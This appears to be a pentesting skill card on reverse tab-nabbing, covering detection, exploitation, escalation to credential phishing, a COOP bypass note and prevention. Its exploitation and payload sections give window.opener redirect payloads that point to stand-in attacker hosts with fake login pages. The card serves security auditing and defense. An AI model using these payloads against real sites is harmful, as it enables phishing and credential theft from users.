---
name: tabnabbing
description: Reverse tab-nabbing: a newly opened context that keeps a window.opener reference navigates the original tab to an attacker page (e.g. a fake login), enabling phishing/credential theft. Triggers: target_blank links without rel=noopener/noreferrer, window.open, user-controlled outbound links. Use when auditing outbound links, share/preview features and OAuth popups.
---

# tabnabbing — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `reverse-tab-nabbing.md`

## Cards

<!-- card:reverse-tab-nabbing.md -->
### ▸ Reverse Tab Nabbing
*source: `methodology/cards/vuln/reverse-tab-nabbing.md`*

# Reverse Tab Nabbing

`pentesting-web/reverse-tab-nabbing.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/reverse-tab-nabbing.md)

> A newly-opened context that retains a window.opener reference can navigate the original tab to an attacker page (e.g. a fake login/session-expired page), harvesting credentials when the victim returns to the tab they trust.

## Fire when you see (fingerprints)
- Links/forms opening new contexts: window.open() without noopener; target to a named (non-_blank) target without rel=noopener; _blank with explicit rel=opener
- User-controlled URL in <a>/<area>/<form> with a named target like target="preview"/"report"
- Trusted outbound destination that can redirect to an attacker-controlled final URL
- Application JS wrappers around window.open
- Response lacking Cross-Origin-Opener-Policy: same-origin (or only same-origin-allow-popups)


## Detection
- Inventory targets in console: [...document.querySelectorAll('a[target],area[target],form[target]')].map(e=>({tag:e.tagName,target:e.target,rel:e.rel,destination:e.href||e.action}))
- Grep loaded JS for window.open and app wrappers
- Trace the real click path; confirm opener via attacker canary page, don't assume missing rel on plain _blank is exploitable (modern browsers give _blank implicit noopener)
- Canary payload reads window.opener!==null and opener?.closed; a null opener alone does not identify which control stopped the chain — check implicit _blank protection, explicit noopener/noreferrer, noopener in window.open features, and COOP on both responses


## Exploitation
- From the opened attacker page call window.opener.location = ... or window.opener.location.replace('https://attacker/login') to repoint the original tab
- Follow full navigation chains: opener belongs to the auxiliary browsing context; a later response severs it only when policy (incompatible COOP) triggers a browsing-context-group switch
- Cross-origin WindowProxy exposes location.href setter and location.replace() (the navigation write needed) even though reads throw SecurityError


## Escalation
- Navigate original tab to a cloned login / 'session expired' page -> credential phishing against a tab the victim already trusts
- If data is also exchanged with the opened context, review postMessage attack surface


## Bypasses
- Cross-Origin-Opener-Policy: same-origin-allow-popups is NOT equivalent to same-origin — it intentionally retains opener references to some cross-origin popups, so it does not prevent the attack


## Payloads
```
<a href="http://attacker/malicious.html" target="_blank" rel="opener">...</a>
window.opener.location = "http://attacker/malicious_redir.html";
Canary: const r={hasOpener:window.opener!==null,openerClosed:window.opener?.closed}; if(r.hasOpener) window.opener.location.replace('https://attacker.example/login');
```


## Tools
- python3 -m http.server (serve vulnerable.html/malicious.html/malicious_redir.html locally)
- Browser DevTools console for querySelectorAll target inventory


## Notes
- Cross-origin WindowProxy surface: window/self/top/parent/opener refs, location (href setter + replace() only), close()/closed/focus()/blur(), frames/length/indexed child windows, postMessage(); other props throw SecurityError or return undefined
- Prevention: rel=noopener on untrusted <a>/<area>/<form> with any new-context target; pass noopener in every window.open feature string; avoid rel=opener for untrusted destinations; COOP: same-origin for defense in depth
- Test in the actual browser/WebView in scope — source inspection alone is unreliable due to popup blocking and target reuse


## Diagrams to review (not in text)
- `https://owasp.org/www-community/assets/images/TABNABBING_OVERVIEW_WITH_LINK.png` — OWASP diagram: parent-child page relationship WITH back link (window.opener reference retained) when no prevention attribute is used
  https://owasp.org/www-community/assets/images/TABNABBING_OVERVIEW_WITH_LINK.png
- `https://owasp.org/www-community/assets/images/TABNABBING_OVERVIEW_WITHOUT_LINK.png` — OWASP diagram: parent-child page relationship WITHOUT back link (opener severed) when prevention attribute is used
  https://owasp.org/www-community/assets/images/TABNABBING_OVERVIEW_WITHOUT_LINK.png


## Related
- postmessage-vulnerabilities/README.md
- special-http-headers.md (COOP/COEP)

---

